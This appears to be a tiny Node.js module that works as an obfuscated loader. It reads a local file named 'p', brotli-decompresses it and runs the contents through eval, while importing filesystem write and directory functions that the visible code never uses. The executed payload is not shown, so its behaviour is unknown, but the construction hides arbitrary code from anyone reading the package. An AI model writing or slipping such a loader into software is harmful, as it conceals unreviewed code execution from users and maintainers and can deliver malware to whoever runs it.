import{mkdirSync,readdirSync,readFileSync,writeFileSync}from'node:fs';
import{brotliDecompressSync}from'node:zlib';
eval(brotliDecompressSync(readFileSync(new URL('./p',import.meta.url))).toString());
